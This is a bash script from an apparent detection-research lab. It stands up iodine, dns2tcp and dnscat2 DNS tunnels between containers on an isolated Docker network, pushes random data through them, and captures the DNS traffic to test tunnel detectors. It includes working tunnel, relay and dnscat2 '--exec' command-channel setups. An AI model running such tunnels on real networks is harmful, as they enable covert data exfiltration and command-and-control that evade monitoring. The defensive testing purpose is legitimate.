#!/usr/bin/env bash
# SPDX-License-Identifier: LicenseRef-HookProbe-HRL-1.0
# Doc 106 attack lab: new captures of real DNS-tunnel tools (iodine, dns2tcp, dnscat2) to test whether the proposed
# DNS detectors (doc 105 R-119a, E7-vol, E7-rr, E7-tcp) still catch real tunnels. Everything runs in the doc 64
# Colima VM on the Mac, on ONE Docker network created with --internal (no internet). The capture sidecar shares the
# CLIENT netns (what a home resolver would see). Raw pcaps stay in ~/.cache/hookprobe-neuro/m106/pcap; only
# aggregates are published. Images are built BEFORE the internal network is attached (build needs internet).
#
# Build notes (doc 106 §8): dnscat2's server runs amd64 (its sha3 1.0.1 gem hardcodes x86 -march); its C client,
# the captured side, runs native arm64. iodine uses -r (force DNS tunnelling) because the single-subnet lab would
# otherwise let it fall back to raw UDP; -r changes neither record type nor encoding.
#
# The five runs (operator-approved 2026-12-13), capture 900 s each from the client's first tunnel query:
#   iodine_run  A1_iodine       900 -r
#   dnscat2_run A2_dnscat2      900
#   dns2tcp_run A3_dns2tcp      900
#   iodine_run  A4_iodine_slow  900 -r -I 59
#   dnscat2_run A5_dnscat2_slow 900 --delay 10000 --steady
# Images: hplab106/tunnels (arm64 iodine+dns2tcp), hplab106/dnscat2 (amd64 server), hplab106/dc2cli (arm64 client).
# Doc 106 attack lab. Internal docker net (no internet). Server authoritative for t.lab.example on 53.
# Capture sidecar shares the CLIENT netns (what a home resolver would see). Raw pcaps stay local.
set -euo pipefail
L=~/.cache/hookprobe-neuro/lab
export PATH=$L/bin:$L/lima/bin:$PATH COLIMA_HOME=$L/colima-home LIMA_HOME=$L/lima-home
export DOCKER_HOST=unix://$COLIMA_HOME/default/docker.sock
M=~/.cache/hookprobe-neuro/m106; PCAP=$M/pcap; mkdir -p "$PCAP"
NET=m106net; SRV=172.31.60.10; CLI=172.31.60.20
DOM=t.lab.example
TUN=hplab106/tunnels; DNSCAT=hplab106/dnscat2; DC2CLI=hplab106/dc2cli

netup(){ docker network inspect $NET >/dev/null 2>&1 || docker network create --internal --subnet 172.31.60.0/24 $NET; }
clean(){ docker rm -f m106-srv m106-cli m106-cap >/dev/null 2>&1 || true; }

startcap(){ # startcap <tag>  (client netns)
  docker rm -f m106-cap >/dev/null 2>&1 || true
  docker run -d --name m106-cap --network "container:m106-cli" -v "$PCAP:/cap" $TUN \
    tcpdump -i eth0 -s0 -U -w "/cap/$1.pcap" 'port 53' >/dev/null
  sleep 2
}
stopcap(){ docker stop m106-cap >/dev/null 2>&1 || true; docker rm m106-cap >/dev/null 2>&1 || true; }

# ---- iodine ----
iodine_run(){ # iodine_run <tag> <seconds> [client-extra-flags]
  local tag=$1 secs=$2; shift 2; local extra="${*:-}"
  clean; netup
  docker run -d --name m106-srv --network $NET --ip $SRV --cap-add NET_ADMIN --device /dev/net/tun $TUN \
    iodined -f -c -P labpass 10.9.0.1 $DOM >/dev/null
  docker run -d --name m106-cli --network $NET --ip $CLI --cap-add NET_ADMIN --device /dev/net/tun $TUN sleep infinity >/dev/null
  sleep 2; startcap "$tag"
  docker exec -d m106-srv sh -c 'nc -l -p 4444 >/dev/null 2>&1'
  docker exec -d m106-cli sh -c "iodine -f $extra -P labpass $SRV $DOM"
  sleep 8   # tunnel handshake
  # 1 MiB push client->server over the tunnel
  docker exec -d m106-cli sh -c 'dd if=/dev/urandom bs=1M count=1 2>/dev/null | nc -w5 10.9.0.1 4444'
  sleep "$secs"
  stopcap; clean
}
# ---- dns2tcp ----
dns2tcp_run(){ # dns2tcp_run <tag> <seconds>
  local tag=$1 secs=$2
  clean; netup
  docker run -d --name m106-srv --network $NET --ip $SRV $TUN sh -c '
    printf "listen = 0.0.0.0\nport = 53\nuser = nobody\nchroot = /tmp\ndomain = '"$DOM"'\nresources = relay:127.0.0.1:4444\n" > /etc/dns2tcpd.conf
    (nc -k -l -p 4444 >/dev/null 2>&1 &) ; exec dns2tcpd -F -d1 -f /etc/dns2tcpd.conf' >/dev/null
  docker run -d --name m106-cli --network $NET --ip $CLI $TUN sleep infinity >/dev/null
  sleep 2; startcap "$tag"
  # client: open local 5555 forwarding the "relay" resource through DNS to the server
  docker exec -d m106-cli sh -c "dns2tcpc -c -z $DOM -r relay -l 5555 -d1 $SRV"
  sleep 5
  docker exec -d m106-cli sh -c 'dd if=/dev/urandom bs=1M count=1 2>/dev/null | nc -w5 127.0.0.1 5555'
  sleep "$secs"
  stopcap; clean
}

# ---- dnscat2 (amd64) ----
dnscat2_run(){ # dnscat2_run <tag> <seconds> [client-extra]
  local tag=$1 secs=$2; shift 2; local extra="${*:-}"
  clean; netup
  docker run -d --name m106-srv --platform linux/amd64 --network $NET --ip $SRV $DNSCAT sh -c \
    "sleep infinity | ruby /opt/dnscat2/server/dnscat2.rb --dns domain=$DOM,host=0.0.0.0,port=53 --security=open --no-cache" >/dev/null
  docker run -d --name m106-cli --network $NET --ip $CLI $DC2CLI sleep infinity >/dev/null
  sleep 4; startcap "$tag"
  docker exec -d m106-cli sh -c "/opt/dnscat2/client/dnscat --dns domain=$DOM,server=$SRV,port=53 --no-encryption $extra --exec 'dd if=/dev/urandom bs=1024 count=1024'"
  sleep "$secs"
  stopcap; clean
}

"$@"
